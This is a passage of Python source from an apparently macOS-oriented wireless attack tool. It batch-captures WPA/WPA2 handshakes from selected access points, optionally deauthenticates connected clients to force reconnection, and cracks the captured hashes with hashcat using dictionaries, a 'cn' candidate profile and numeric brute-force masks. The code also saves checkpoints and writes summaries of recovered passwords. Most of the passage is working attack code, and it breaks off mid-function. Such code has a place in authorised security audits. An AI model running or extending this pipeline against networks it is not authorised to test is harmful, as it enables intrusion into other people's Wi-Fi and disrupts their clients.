                 'fallback_slice', 'hashcat_virtmulti', 'candidate_profile', 'candidate_year',
                 'factory_profiles', 'optimize', 'deauth', 'cleanup', 'capture_only')
        config = {name: getattr(self.args, name, None) for name in names}
        config['hashcat_path'] = self.hashcat_path
        config['batch_bssids'] = list(self.args.batch or [])
        return config

    def _potfile_for_result(self, result=None):
        path = (result or {}).get('potfile') or join(self.batch_directory, 'hashcat.potfile')
        return confined_artifact_path(self.batch_directory, path)

    def _export_recovered(self, hashcat_file, potfile=None):
        recovered = join(dirname(hashcat_file), 'recovered.txt')
        temporary = recovered + '.tmp'
        try:
            export = subprocess.run(
                [self.hashcat_path, '-m', '22000', '--show', hashcat_file,
                 '--potfile-path', potfile or self._potfile_for_result(),
                 '--outfile', temporary, '--outfile-format', '2'],
                capture_output=True, text=True, stdin=subprocess.DEVNULL, timeout=30)
            if export.returncode == 0 and exists(temporary) and os.path.getsize(temporary) > 0:
                os.replace(temporary, recovered)
                return True
            return False
        finally:
            if exists(temporary):
                os.remove(temporary)

    @staticmethod
    def _saved_hash_rows(path, bssid):
        if not path or not os.path.isfile(path):
            return []
        rows = []
        with open(path, encoding='utf-8', errors='replace') as stream:
            for line in stream:
                fields = line.rstrip().split('*')
                if len(fields) > 5 and fields[0] == 'WPA' and fields[3].lower() == bssid.replace(':', ''):
                    rows.append(line.rstrip() + '\n')
        return rows

    def _reconcile_saved_results(self, results, guess_enabled):
        selected = set(self.args.batch or [])
        excluded = {self._base_ssid(ssid) for ssid in self.args.exclude_ssid}
        by_bssid = {result['bssid']: result for result in results}
        for folder in Path(self.batch_directory).iterdir():
            if not folder.is_dir() or not re.fullmatch(r'(?:[0-9a-fA-F]{2}-){5}[0-9a-fA-F]{2}', folder.name):
                continue
            bssid = folder.name.replace('-', ':').lower()
            if bssid in by_bssid or (selected and bssid not in selected):
                continue
            hashes = str(folder / os.path.basename(self.hashcat_file))
            rows = self._saved_hash_rows(hashes, bssid)
            if rows:
                try:
                    ssid = bytes.fromhex(rows[0].split('*')[5]).decode('utf-8', errors='replace')
                except ValueError:
                    ssid = ''
                result = {'bssid': bssid, 'ssid': ssid, 'rssi': None, 'status': 'captured',
                          'hashcat_file': hashes,
                          'capture_file': str(folder / os.path.basename(self.capture_file))}
                results.append(result)
                by_bssid[bssid] = result
                self.log.info('Recovered captured-but-unqueued AP from disk: %s', bssid)
        original_capture, original_hashes = self.capture_file, self.hashcat_file
        try:
            for result in results:
                bssid = result['bssid']
                result.pop('_recovered_verified', None)
                result['excluded'] = bool((selected and bssid not in selected)
                                          or self._base_ssid(result.get('ssid', '')) in excluded)
                if result['excluded']:
                    continue
                folder = join(self.batch_directory, bssid.replace(':', '-'))
                result.setdefault('hashcat_file', join(folder, os.path.basename(original_hashes)))
                result.setdefault('capture_file', join(folder, os.path.basename(original_capture)))
                recovered_path = join(dirname(result['hashcat_file']), 'recovered.txt')
                rows = self._saved_hash_rows(result['hashcat_file'], bssid)
                if not rows:
                    recovered = result.get('recovered_file', recovered_path)
                    if (result.get('guess_status') == 'recovered' and os.path.isfile(recovered)
                            and os.path.getsize(recovered) > 0):
                        self.log.info('Already recovered AP retained after input cleanup: %s', bssid)
                        continue
                    for raw in (result.get('capture_file'), result.get('channel_capture_file')):
                        if raw and os.path.isfile(raw):
                            os.makedirs(dirname(result['hashcat_file']), mode=0o700, exist_ok=True)
                            self.capture_file, self.hashcat_file = raw, result['hashcat_file']
                            try:
                                converted = self._convert_captures([bssid], quiet=True)
                            except (OSError, subprocess.SubprocessError, ValueError) as error:
                                self.log.warning('Could not restore saved capture for %s: %s', bssid, error)
                                continue
                            if converted:
                                rows = self._saved_hash_rows(result['hashcat_file'], bssid)
                                if rows:
                                    self.log.info('Restored hash input from saved capture for %s', bssid)
                                    break
                if rows:
                    result['status'] = 'captured'
                    potfile = self._potfile_for_result(result)
                    if (guess_enabled and exists(potfile)
                            and self._export_recovered(result['hashcat_file'], potfile=potfile)):
                        result['_recovered_verified'] = True
                        result.update(guess_status='recovered', recovered_file=recovered_path)
                elif result.get('status') == 'captured':
                    result['status'] = 'pending'
                    self.log.warning('Saved AP has no usable input; capture will be retried: %s', bssid)
        finally:
            self.capture_file, self.hashcat_file = original_capture, original_hashes

    def _cleanup_allowed(self, result, guess_enabled):
        if result.get('excluded') or result.get('status') != 'captured' or result.get('capture_error'):
            return False
        if not guess_enabled:
            return True
        if result.get('guess_status') == 'recovered':
            return True
        if result.get('guess_status') != 'exhausted':
            return False
        if result.get('offline', {}).get('profile'):
            return all(stage.get('status') in ('exhausted', 'recovered', 'skipped')
                       for stage in result['offline'].get('stages', {}).values())
        stages = result.get('offline', {}).get('fallback', {})
        if any(stage.get('status') not in ('exhausted', 'recovered') for stage in stages.values()):
            return False
        if not self.args.bruteforce_fallback or self.args.mode != 1:
            return True
        return all(stages.get(str(digits), {}).get('status') in ('exhausted', 'recovered')
                   for digits in range(self.args.fallback_min_digits, self.args.fallback_max_digits + 1))

    def run_batch(self) -> int:
        if self.args.dry_run:
            if getattr(self.args, 'resume', None):
                self.log.info('DRY RUN: Would resume %s, preserve completed work and rescan current channels', self.args.resume)
            return self._run_batch_directory(None, self.resume_document)
        parent = Path(self.args.output_dir).expanduser().resolve()
        parent.mkdir(parents=True, mode=0o700, exist_ok=True)
        directory = self.args.resume if getattr(self.args, 'resume', None) else tempfile.mkdtemp(
            prefix=time.strftime('%Y%m%d-%H%M%S-'), dir=parent)
        with RunDirectoryLock(directory):
            saved = load_run_state(directory) if getattr(self.args, 'resume', None) else None
            recover_orphan(saved.get('active_process') if saved else None, self.log)
            self.batch_stop_event = threading.Event()
            handler = logging.FileHandler(join(directory, 'run.log'), encoding='utf-8')
            handler.setFormatter(logging.Formatter('%(asctime)s [%(levelname)s] %(message)s'))
            self.log.addHandler(handler)
            previous_signals = {}
            if threading.current_thread() is threading.main_thread():
                def stop_from_signal(number, frame):
                    self.batch_stop_event.set()
                    raise KeyboardInterrupt
                for number in (signal.SIGINT, signal.SIGTERM, signal.SIGHUP):
                    previous_signals[number] = signal.signal(number, stop_from_signal)
            try:
                if self.args.recapture:
                    attempts = prepare_ap_recapture(
                        directory, saved, self.args.recapture, self.capture_file, self.hashcat_file)
                    saved['config'] = self._batch_config()
                    saved['active_process'] = None
                    atomic_json(join(directory, 'state.json'), saved)
                    for bssid, attempt in attempts:
                        self.log.info('Fresh capture requested for %s: %s; previous attempts retained and other APs continue',
                                      bssid, attempt)
                return self._run_batch_directory(str(Path(directory).resolve()), saved)
            finally:
                self.batch_stop_event.set()
                for number, old in previous_signals.items():
                    signal.signal(number, old)
                self.log.removeHandler(handler)
                handler.close()
                self._save_offline_state = None
                self.offline_scheduler = None

    def _run_batch_directory(self, directory, saved) -> int:
        """Rescan and capture multiple rounds with concurrent offline guessing."""
        if self.args.dry_run:
            rounds = str(self.args.rounds) if self.args.rounds else 'unlimited'
            for bssid in self.args.recapture:
                self.log.info('DRY RUN: Would start a fresh capture/password attempt for %s; other AP checkpoints are retained',
                              bssid)
            if self.args.offline:
                self.log.info('DRY RUN: Offline-only execution uses saved hashes and the existing stage checkpoints')
            else:
                self.log.info(f"DRY RUN: Would rescan before each round, with {rounds} rounds and a {self.args.run_hours:g}h scan/capture limit.")
                self.log.info("DRY RUN: Would group selected APs by band and channel, listen to each group together, and visit strongest groups first.")
                for bssid in dict.fromkeys(self.args.batch or []):
                    self.log.info(f"DRY RUN: Would capture {bssid} for up to {self.args.capture_timeout}s")
            if not self.args.capture_only:
                self.log.info('DRY RUN: Would guess in mode %s using %s%s', self.args.mode,
                              self.args.wordlist or self.args.pattern,
                              '' if self.args.offline else ' alongside capture')
                if self.args.mode == 1 and self.args.candidate_profile == 'cn':
                    self.log.info('DRY RUN: cn profile defaults are stages 1-6; extended stages 7-10 are %s',
                                  'enabled' if self.args.bruteforce_fallback else 'disabled')
                    self.log.info('DRY RUN: Stage 10 uses dates + two digits, repeated five-digit blocks and finite fragments; no exhaustive 10-digit mask')
                    self.log.info('DRY RUN: Old offline progress restarts once on migration; subsequent cn-profile runs resume their own checkpoints')
                    if self.args.reset_offline_progress:
                        self.log.info('DRY RUN: Would explicitly restart cn offline stages, preserving captures')
                elif self.args.mode == 1 and self.args.bruteforce_fallback:
                    self.log.info('DRY RUN: Idle fallback uses %d-%d numeric digits, %ds slices; dictionaries preempt and checkpoints resume',
                                  self.args.fallback_min_digits, self.args.fallback_max_digits, self.args.fallback_slice)
            return 0

        started_at = time.monotonic()
        deadline = started_at + self.args.run_hours * 3600
        self.batch_directory = directory
        summary_path = join(directory, 'summary.json')
        state_path = join(directory, 'state.json')
        original_capture = self.capture_file
        original_hashcat = self.hashcat_file
        results = [dict(item) for item in (saved or {}).get('results', []) if isinstance(item, dict)]
        for result in results:
            result['bssid'] = parse_bssid(result['bssid'])
        targets = []
        progress = dict((saved or {}).get('progress', {}))
        progress.setdefault('rounds_completed', 0)
        progress['stop_reason'] = None
        progress['run_hours'] = self.args.run_hours
        previous_elapsed = progress.get('total_elapsed_seconds', progress.get('elapsed_seconds', 0))
        results_lock = threading.RLock()
        stop_guessing = self.batch_stop_event
        guess_enabled = not self.args.capture_only and self.args.mode != 3
        config = self._batch_config()
        tool_fingerprint = file_fingerprint(self.hashcat_path) if os.path.isfile(self.hashcat_path) else 'missing'
        config['hashcat_binary_sha256'] = tool_fingerprint
        if guess_enabled and Path(self.hashcat_path).name == 'hashcat':
            try:
                version = subprocess.run([self.hashcat_path, '--version'], capture_output=True,
                                         text=True, timeout=5)
                config['hashcat_version'] = version.stdout.strip()
            except (OSError, subprocess.SubprocessError):
                config['hashcat_version'] = 'unknown'
        else:
            config['hashcat_version'] = 'custom executable'
        self._active_process = None

        last_recovery_report = None
        announced_recoveries = set()

        def save_results():
            nonlocal last_recovery_report
            with results_lock:
                progress['elapsed_seconds'] = max(0, time.monotonic() - started_at)
                progress['total_elapsed_seconds'] = previous_elapsed + progress['elapsed_seconds']
                atomic_json(state_path, {
                    'schema_version': STATE_VERSION, 'run_id': Path(directory).name,
                    'run_directory': directory,
                    'config': config, 'results': results, 'progress': progress,
                    'active_process': self._active_process,
                })
                self._save_batch_results(summary_path, results, progress)
                recoveries = read_recoveries(directory, results)
                report = format_recoveries(directory, recoveries)
                if report != last_recovery_report:
                    write_recovery_summary(directory, report)
                    last_recovery_report = report
                for row in recoveries:
                    identity = (row['bssid'], tuple(row['passwords']))
                    if row['passwords'] and identity not in announced_recoveries:
                        self.log.info('\n%s', format_recoveries(directory, [row]).rstrip('\n'))
                        announced_recoveries.add(identity)

        self._save_offline_state = save_results
        if saved is not None:
            self.log.info('Resuming batch output: %s (%s)', directory, saved.get('_loaded_from'))
            self._reconcile_saved_results(results, guess_enabled)
        else:
            self.log.info('Batch output: %s', directory)
        results_by_bssid = {result['bssid']: result for result in results}
        save_results()
        rounds = str(self.args.rounds) if self.args.rounds else 'unlimited'
        self.log.info(f'Batch limits: {rounds} rounds, {self.args.run_hours:g}h for this start/resume')
        guess_thread = None
        candidate_profile = None
        if guess_enabled and self.args.mode == 1 and self.args.candidate_profile == 'cn':
            self.log.info('Preparing/verifying cn candidate inputs (default 1-6, extended 7-10)...')
            candidate_profile = prepare_profile(
                self.args.wordlist, Path(BASE_DIR) / 'wordlists',
                Path(BASE_DIR) / 'wordlists' / 'generated', self.args.candidate_year)
            self.log.info('Candidate inputs: %s; merged dictionary %s words; date upper year %d',
                          candidate_profile.directory, f"{candidate_profile.counts['dictionary']:,}",
                          self.args.candidate_year)

        def execute(task, preempt, rotate):
            self.last_hashcat_returncode = None
            self.last_hashcat_outcome = None
            if task.stage is not None:
                command = task.stage.command(self.hashcat_path, task.result['hashcat_file'])
                if self.args.optimize:
                    command.append('-O')
                success = self._run_hashcat(command, hashcat_file=task.result['hashcat_file'],
                                           stop_event=stop_guessing, task=task,
                                           preempt_event=preempt,
                                           deadline=deadline if task.stage.group == 'extended' else None,
                                           slice_seconds=self.args.fallback_slice, rotate=rotate)
            elif task.kind == 'dictionary':
                success = self.crack_capture(hashcat_file=task.result['hashcat_file'],
                                             stop_event=stop_guessing, task=task)
            else:
                command = [self.hashcat_path, '-m', '22000', '-a', '3',
                           task.result['hashcat_file'], '?d' * task.digits, '--markov-disable']
                if self.args.optimize:
                    command.append('-O')
                success = self._run_hashcat(command, hashcat_file=task.result['hashcat_file'],
                                           stop_event=stop_guessing, task=task,
                                           preempt_event=preempt, deadline=deadline,
                                           slice_seconds=self.args.fallback_slice, rotate=rotate)
            if self.last_hashcat_outcome is not None:
                return self.last_hashcat_outcome
            code = self.last_hashcat_returncode
            if not success:
                return TaskOutcome('interrupted' if stop_guessing.is_set() else 'failed', code or -1)
            return TaskOutcome('exhausted' if code == 1 else 'recovered', code or 0)

        if guess_enabled:
            if candidate_profile is not None:
                self.offline_scheduler = ProfileScheduler(
                    results, execute, lambda result: candidate_profile.stages(
                        result['bssid'], self.factory_profiles),
                    profile_id=PROFILE_ID, deadline=deadline, stop_event=stop_guessing,
                    lock=results_lock, snapshot=save_results, logger=self.log,
                    tool_fingerprint=tool_fingerprint + ':optimize=' + str(self.args.optimize),
                    reset_progress=self.args.reset_offline_progress,
                    extended=self.args.bruteforce_fallback)
            else:
                self.offline_scheduler = OfflineScheduler(
                    results, execute, wordlist=self.args.wordlist, mode=self.args.mode,
                    fallback=self.args.bruteforce_fallback,
                    min_digits=self.args.fallback_min_digits, max_digits=self.args.fallback_max_digits,
                    slice_seconds=self.args.fallback_slice, deadline=deadline,
                    stop_event=stop_guessing, lock=results_lock, snapshot=save_results,
                    logger=self.log, tool_fingerprint=tool_fingerprint,
                    options_fingerprint=json.dumps({'mode': self.args.mode, 'pattern': self.args.pattern,
                                                    'optimize': self.args.optimize,
                                                    'fallback_charset': 'digits', 'markov_disable': True}, sort_keys=True))
            guess_thread = self.offline_scheduler
            for result in results:
                if (result.get('status') == 'captured' and not result.get('excluded')
                        and os.path.isfile(result.get('hashcat_file', ''))):
                    self.offline_scheduler.submit(result)
                elif self.args.offline and not result.get('excluded') and result.get('guess_status') != 'recovered':
                    self.log.info('Skipping offline AP without usable saved hashes: %s', result['bssid'])

        def publish_hashes(hashes):
            with results_lock:
                for network in targets:
                    result = results_by_bssid[network['bssid'].lower()]
                    if result['bssid'] not in hashes or result['status'] == 'captured':
                        continue
                    temporary_file = result['hashcat_file'] + '.tmp'
                    with open(temporary_file, 'w', encoding='utf-8') as output:
                        output.writelines(hashes[result['bssid']])
                        output.flush()
                        os.fsync(output.fileno())
                    os.replace(temporary_file, result['hashcat_file'])
                    result['status'] = 'captured'
                    if guess_enabled:
                        if stop_guessing.is_set():
                            result['guess_status'] = 'interrupted'
                        else:
                            self.offline_scheduler.submit(result)
                            self.log.info(f'Offline guessing queued for {result["ssid"]} ({result["bssid"]})')
                save_results()

        try:
            if guess_enabled:
                guess_thread.start()
                self.log.info('Offline-only guessing uses the saved run and shared stage checkpoints.' if self.args.offline
                              else "Offline guessing will start as each AP is verified, alongside channel capture.")
            previous_directories = [int(path.name.split('-')[1]) for path in Path(directory).glob('channels/round-*')
                                    if re.fullmatch(r'round-\d+', path.name)]
            round_number = max([progress.get('last_round', progress['rounds_completed'])] + previous_directories)
            rounds_this_start = 0
            while (not self.args.offline and (not self.args.rounds or rounds_this_start < self.args.rounds)
                   and time.monotonic() < deadline and not stop_guessing.is_set()):
                round_number += 1
                rounds_this_start += 1
                progress['last_round'] = round_number
                round_started = time.monotonic()
                remaining_hours = max(0, deadline - round_started) / 3600
                self.log.info(f"[Round {rounds_this_start}/{rounds}] Rescanning networks, {remaining_hours:.2f}h remaining (directory round {round_number})")
                self.capture_file = original_capture
                self.hashcat_file = original_hashcat
                try:
                    scan_success = self.scan_networks()
                    if not scan_success and self.saved_ssid and time.monotonic() < deadline:
                        self.log.warning("Scan failed after capture. Restoring Wi-Fi before retrying the scan.")
                        self.reconnect_to_network(self.saved_ssid)
                        scan_success = time.monotonic() < deadline and self.scan_networks()
                except Exception as error:
                    scan_success = False
                    self.log.error(f"Round {round_number} scan failed: {error}")
                targets = self.select_batch_networks() if scan_success else []
                found = {network['bssid'].lower() for network in self.networks
                         if network.get('bssid')} if scan_success else set()
                visible = {network['bssid'].lower() for network in targets}
                groups = {}
                with results_lock:
                    for network in targets:
                        bssid = network['bssid'].lower()
                        result = results_by_bssid.get(bssid)
                        if result is None:
                            result = {'bssid': bssid, 'status': 'pending'}
                            results.append(result)
                            results_by_bssid[bssid] = result
                        result.update(ssid=network['ssid'], rssi=network['rssi'],
                                      channel=network['channel_number'])
                        if result['status'] == 'captured':
                            continue
                        ap_root = join(self.batch_directory, bssid.replace(':', '-'))
                        ap_dir = (dirname(confined_artifact_path(ap_root, result['hashcat_file']))
                                  if result.get('hashcat_file') else ap_root)
                        os.makedirs(ap_dir, mode=0o700, exist_ok=True)
                        result.update(
                            status='pending', round=round_number,
                            capture_file=join(ap_dir, os.path.basename(original_capture)),
                            hashcat_file=join(ap_dir, os.path.basename(original_hashcat)),
                        )
                        result.pop('capture_error', None)
                        result.pop('error', None)
                        result.pop('conversion_log', None)
                        key = (network.get('channel_band'), network['channel_number'])
                        groups.setdefault(key, []).append(network)
                    for bssid in dict.fromkeys(self.args.batch or []):
                        if bssid not in found:
                            if bssid not in results_by_bssid:
                                result = {'bssid': bssid, 'status': 'not_found'}
                                results.append(result)
                                results_by_bssid[bssid] = result
                            self.log.warning(f"Requested BSSID was not found in round {round_number}: {bssid}")
                    if scan_success:
                        for result in results:
                            if result['status'] != 'captured' and result['bssid'] not in visible:
                                result['status'] = 'not_found'
                    save_results()
                if not groups:
                    self.log.info(f"Round {round_number} has no pending targets to capture")
                for index, ((band, channel), networks) in enumerate(groups.items()):
                    if time.monotonic() >= deadline or stop_guessing.is_set():
                        break
                    band_name = {1: '2.4GHz', 2: '5GHz', 3: '6GHz'}.get(band, 'unknown-band')
                    channel_dir = join(self.batch_directory, 'channels', f'round-{round_number:04d}', f'{band_name}-{channel}')
                    os.makedirs(channel_dir, mode=0o700)
                    channel_capture = join(channel_dir, os.path.basename(original_capture))
                    channel_hashes = join(channel_dir, os.path.basename(original_hashcat))
                    self.capture_file = channel_capture
                    self.hashcat_file = channel_hashes
                    bssids = [network['bssid'].lower() for network in networks]
                    group_results = [results_by_bssid[bssid] for bssid in bssids]
                    with results_lock:
                        for result in group_results:
                            result.update(status='listening', channel_capture_file=channel_capture)
                        save_results()
                    self.log.info(f"[{index + 1}/{len(groups)} channels] Listening to {len(bssids)} APs on {band_name} channel {channel}")
                    interrupted = False
                    channel_processed = False
                    hashes = {}
                    try:
                        try:
                            if guess_enabled:
                                hashes = self.capture_networks(
                                    bssids, networks[0]['channel_object'], on_verified=publish_hashes, deadline=deadline)
                            else:
                                hashes = self.capture_networks(bssids, networks[0]['channel_object'], deadline=deadline)
                        except KeyboardInterrupt:
                            interrupted = True
                            stop_guessing.set()
                            try:
                                hashes = self._convert_captures(bssids, quiet=True)
                            except Exception as error:
                                self.log.error(f"Could not validate the interrupted capture: {error}")

                        publish_hashes(hashes)
                        capture_paths = {result['bssid']: result['capture_file'] for result in group_results}
                        if exists(channel_capture):
                            self._split_channel_capture(channel_capture, capture_paths)
                        report_file = os.path.splitext(channel_hashes)[0] + '.conversion.log'
                        with results_lock:
                            for result in group_results:
                                if exists(report_file):
                                    result['conversion_log'] = report_file
                                if result['status'] != 'captured':
                                    result['status'] = 'interrupted' if interrupted else 'failed'
                            save_results()
                        channel_processed = True
                        if interrupted:
                            raise KeyboardInterrupt

                        for network in networks:
                            result = results_by_bssid[network['bssid'].lower()]
                            self.log.info(f"Capture result for {network['ssid']} ({result['bssid']}): {result['status']}")
                    except KeyboardInterrupt:
                        interrupted = True
                        stop_guessing.set()
                        with results_lock:
                            for result in group_results:
                                if result['status'] == 'listening':
                                    result['status'] = 'interrupted'
                        raise
                    except Exception as error:
                        with results_lock:
                            for result in group_results:
                                result['capture_error'] = str(error)
                                if result['status'] == 'listening':
                                    result.update(status='failed', error=str(error))
                        self.log.error(f"Channel processing failed: {error}")
                    finally:
                        with results_lock:
                            save_results()
                        if (self.args.cleanup and not interrupted and channel_processed
                                and all(self._cleanup_allowed(result, guess_enabled)
                                        for result in group_results)):
                            for path in (channel_capture, channel_hashes):
                                if exists(path):
                                    os.remove(path)

                else:
                    with results_lock:
                        progress['rounds_completed'] += 1
                with results_lock:
                    save_results()
                if self.args.rounds and rounds_this_start >= self.args.rounds:
                    break
                remaining = deadline - time.monotonic()
                if remaining <= 0:
                    break
                delay = min(max(0, 10 - (time.monotonic() - round_started)), remaining)
                if delay > 0:
                    self.log.info(f"Next round scan in {delay:.1f}s")
                    time.sleep(delay)
            with results_lock:
                progress['stop_reason'] = ('error' if guess_thread and guess_thread.error else
                                          'interrupted' if stop_guessing.is_set() else
                                          'offline_complete' if self.args.offline else
                                          'duration_limit' if time.monotonic() >= deadline else 'round_limit')
                save_results()
            if not self.args.offline:
                self.log.info(f"Batch scan/capture finished after {rounds_this_start} round(s) this start ({progress['stop_reason']})")
            if guess_enabled:
                self.log.info("Waiting for pending offline guessing tasks.")
        except BaseException as error:
            stop_guessing.set()
            with results_lock:
                progress['stop_reason'] = 'interrupted' if isinstance(error, KeyboardInterrupt) else 'error'
            raise
        finally:
            interrupted_while_waiting = False
            if guess_thread is not None and guess_thread.ident is not None:
                guess_thread.finish_capture()
                while True:
                    try:
                        guess_thread.join(timeout=0.5)
                        if not guess_thread.is_alive():
                            break
                    except KeyboardInterrupt:
                        stop_guessing.set()
                        interrupted_while_waiting = True
                        with results_lock:
                            progress['stop_reason'] = 'interrupted'
            try:
                if not stop_guessing.is_set():
                    for result in results:
                        if self._cleanup_allowed(result, guess_enabled):
                            self.capture_file = result['capture_file']
                            self.hashcat_file = result['hashcat_file']
                            self.cleanup()
            finally:
                self.capture_file = original_capture
                self.hashcat_file = original_hashcat
                self.batch_directory = None
                with results_lock:
                    if self.args.offline:
                        progress['stop_reason'] = ('error' if guess_thread and guess_thread.error else
                                                  'interrupted' if stop_guessing.is_set() else
                                                  'duration_limit' if any(r.get('fallback_status') == 'budget_ended'
                                                                         for r in results) else 'offline_complete')
                    save_results()
                self.log.info(f"Batch summary: {summary_path}")
                self.log.info('\n%s', last_recovery_report.rstrip('\n'))
                self.log.info('Readable recovery summary: %s', join(directory, 'recovered-summary.txt'))
            if interrupted_while_waiting:
                raise KeyboardInterrupt

        considered = [result for result in results if not result.get('excluded')
                      and (not self.args.offline or result.get('status') == 'captured')]
        if self.args.offline and not considered:
            self.log.error('No usable saved captures for offline execution in %s', directory)
        failed = (not considered if self.args.offline else not results) or bool(guess_thread and guess_thread.error) or any(
            result['status'] != 'captured'
            or bool(result.get('capture_error'))
            or (guess_enabled and result.get('guess_status') not in ('recovered', 'exhausted'))
            or result.get('fallback_status') == 'failed'
            for result in considered
        )
        return 1 if failed else 0

    @staticmethod
    def _split_channel_capture(capture_file: str, output_paths: Dict[str, str]) -> None:
        """Preserve raw packets and timestamps in separate AP capture files."""
        from scapy.layers.dot11 import Dot11, RadioTap
        from scapy.utils import RawPcapReader, RawPcapWriter

        with RawPcapReader(capture_file) as reader, ExitStack() as stack:
            if reader.linktype not in (105, 127):
                raise ValueError(f"Unsupported Wi-Fi capture link type: {reader.linktype}")
            decoder = RadioTap if reader.linktype == 127 else Dot11
            writers = {}
            for bssid, path in output_paths.items():
                writer = RawPcapWriter(path, linktype=reader.linktype,
                                       snaplen=reader.snaplen, nano=reader.nano, sync=True)
                stack.callback(writer.close)
                writer.write_header(None)
                writers[bssid] = writer
            for raw, metadata in reader:
                try:
                    packet = decoder(raw)
                    dot11 = packet.getlayer(Dot11)
                except Exception:
                    continue
                if dot11 is None:
                    continue
                addresses = {address.lower() for address in (dot11.addr1, dot11.addr2, dot11.addr3)
                             if address}
                for bssid in addresses.intersection(writers):
                    writers[bssid].write_packet(raw, sec=metadata.sec, usec=metadata.usec,
                                               caplen=metadata.caplen, wirelen=metadata.wirelen)

    @staticmethod
    def _stop_capture_process(process) -> None:
        """Stop the capture process group and reap the subprocess."""
        try:
            os.killpg(process.pid, signal.SIGTERM)
        except ProcessLookupError:
            process.terminate()
        try:
            process.wait(timeout=5)
        except subprocess.TimeoutExpired:
            try:
                os.killpg(process.pid, signal.SIGKILL)
            except ProcessLookupError:
                process.kill()
            process.wait()
    
    def capture_network(self, bssid: str, channel) -> bool:
        """Capture and validate a handshake for one selected AP."""
        return bssid.lower() in self.capture_networks([bssid], channel)

    @staticmethod
    def _capture_filter(bssids: List[str]) -> str:
        address_filters = [
            f'(wlan addr1 {bssid} or wlan addr2 {bssid} or wlan addr3 {bssid})'
            for bssid in bssids
        ]
        # Also match the aligned LLC header in padded three-address QoS frames.
        padded_eapol = ('(type data and wlan[28:4] = 0xaaaa0300 and '
                        '(wlan[32:4] = 0x0000888e or wlan[32:4] = 0x00f8888e))')
        frames = ('(type mgt subtype beacon or type mgt subtype probe-resp '
                  'or type mgt subtype assoc-req or type mgt subtype reassoc-req '
                  'or ether proto 0x888e or ' + padded_eapol + ')')
        return frames + ' and (' + ' or '.join(address_filters) + ')'

    def capture_networks(self, bssids: List[str], channel,
                         on_verified: Optional[Callable[[Dict[str, List[str]]], None]] = None,
                         deadline: Optional[float] = None
                         ) -> Dict[str, List[str]]:
        """Capture WPA/WPA2 handshakes for APs sharing a channel.

        Lifecycle
        ---------
        1. Disassociate from current network (CoreWLAN) so the interface is free.
        2. Tune the interface to the target channel via CoreWLAN
           setWLANChannel_error_() — must happen *before* RFMON is activated
           because pcap_activate() takes over the interface.
        3. Build and launch the capture backend (AirSnare or zizzania) via sudo.
           AirSnare activates RFMON, optionally sends deauth frames, and writes
           captured frames to a pcap file.
        4. Stream AirSnare's stderr output (merged into stdout) in real-time
           through a daemon reader thread → queue to avoid blocking the timeout
           check (see _enqueue_output inner function).
        5. After AirSnare exits (handshake captured, Ctrl-C, or timeout), convert
           the pcap to hashcat-22000 format using hcxpcapngtool.

        AirSnare log-level note
        -----------------------
        AirSnare's default log level is ERROR (0 — only [!] messages).
        We always pass at least -v (INFO level, [+] messages) so "New client"
        and "^_^ Full handshake" events appear in the output stream.  With
        --verbose, -vvv is passed to also surface DEBUG-level deauth events.

        Args:
            bssids:  Target AP BSSIDs sharing the selected channel.
            channel: CWChannel object returned by CWNetwork.wlanChannel().
                     Used for CoreWLAN channel tuning and, when channelNumber()
                     is extractable, passed as -c <n> to AirSnare.
            on_verified: Called with newly usable AP hashes while listening.
            deadline: Absolute monotonic time at which batch capture ends.

        Returns:
            Usable hash lines indexed by target BSSID.
        """
        bssids = list(dict.fromkeys(bssid.lower() for bssid in bssids))
        if not bssids:
            return {}
        if deadline is not None and time.monotonic() >= deadline:
            self.log.info("Batch time limit reached before channel capture")
            return {}
        if self.args.dry_run:
            self.log.info(f"DRY RUN: Would capture {', '.join(bssids)} for up to {self.args.capture_timeout}s")
            return {bssid: [] for bssid in bssids}

        process = None
        verified_hashes = {}
        try:
            if not self.sudo_session.ensure():
                return {}
            if not self.saved_ssid:
                self.saved_ssid = self.cwlan_interface.ssid()
            # Step 1: Disassociate.  CoreWLAN requires the interface to be
            # disassociated before setWLANChannel_error_() can change the channel.
            self.cwlan_interface.disassociate()

            # Step 2: Set the channel
            success, error = self.cwlan_interface.setWLANChannel_error_(channel, None)
            if not success or error:
                self.log.error(f"Could not tune the target channel: {error}")
                return {}

            # Determine the network interface
            iface = self.resolve_interface()
            if not iface:
                self.log.error("No WiFi interface detected.")
                return {}
            self.log.info(f"Using interface: {iface}")

            self.log.info(f"Initiating shared handshake capture on {len(bssids)} BSSID(s): {', '.join(bssids)}")

            # Explain what's happening
            print("\n" + "="*70)
            print("Waiting for WPA Handshake")
            print("="*70)
            print(f"\n{self.capture_tool} is now listening for a handshake. This happens when:")
            print("  1. A client connects to the network")
            print("  2. A client reconnects after disconnection")

            if not self.args.deauth:
                print("\nPassive capture is enabled")
                print("  - Waiting passively for clients to connect naturally")
                print("  - This can take 5-30 minutes or longer")
            else:
                print("\n✓ Deauth is ENABLED")
                print("  - Actively disconnecting clients to force reconnection")
                print("  - Handshake should be captured within 1-5 minutes")
                # Warn on Apple Silicon macOS — built-in Wi-Fi does not support pcap_inject().
                # Note: platform.machine() == 'arm64' also matches Linux ARM (Raspberry Pi),
                # so the additional Darwin check is required to avoid false positives.
                if platform.system() == 'Darwin' and platform.machine() == 'arm64':
                    print("\n⚠️  WARNING: Apple Silicon detected")
                    print("  Packet injection (deauth) is NOT supported on the built-in Wi-Fi")
                    print("  adapter of Apple Silicon Macs. AirSnare will likely exit with an")
                    print("  injection error.")
                    print("  → Use passive mode (omit -d) or an external USB Wi-Fi adapter.")

            print("\nPress Ctrl+C to abort capture")
            print("="*70 + "\n")

            # Build the command with verbose output
            channel_number = None
            try:
                if hasattr(channel, 'channelNumber'):
                    cn_attr = channel.channelNumber
                    channel_number = cn_attr() if callable(cn_attr) else cn_attr
                elif isinstance(channel, int):
                    channel_number = channel
            except Exception:
                channel_number = None

            # On macOS, CoreWLAN already set the channel before this subprocess
            # starts (see setWLANChannel_error_() call above).  Passing -c to
            # the capture tool triggers its own channel-setting logic which
            # calls networksetup / airport — both removed / broken on macOS 15+.
            # Skip -c on macOS; the interface is already on the right channel.
            pass_channel = channel_number and platform.system() != 'Darwin'

            if self.capture_tool == 'tcpdump':
                cmd = ['sudo', '-n', self.capture_path, '-i', iface, '-I', '-U', '-n',
                       '-s', '0', '-w', self.capture_file, self._capture_filter(bssids)]
            else:
                cmd = ['sudo', '-n', self.capture_path, '-i', iface, '-w', self.capture_file]
                for bssid in bssids:
                    cmd.extend(['-b', bssid])
                if pass_channel:
                    cmd.extend(['-c', str(channel_number)])
                if not self.args.deauth:
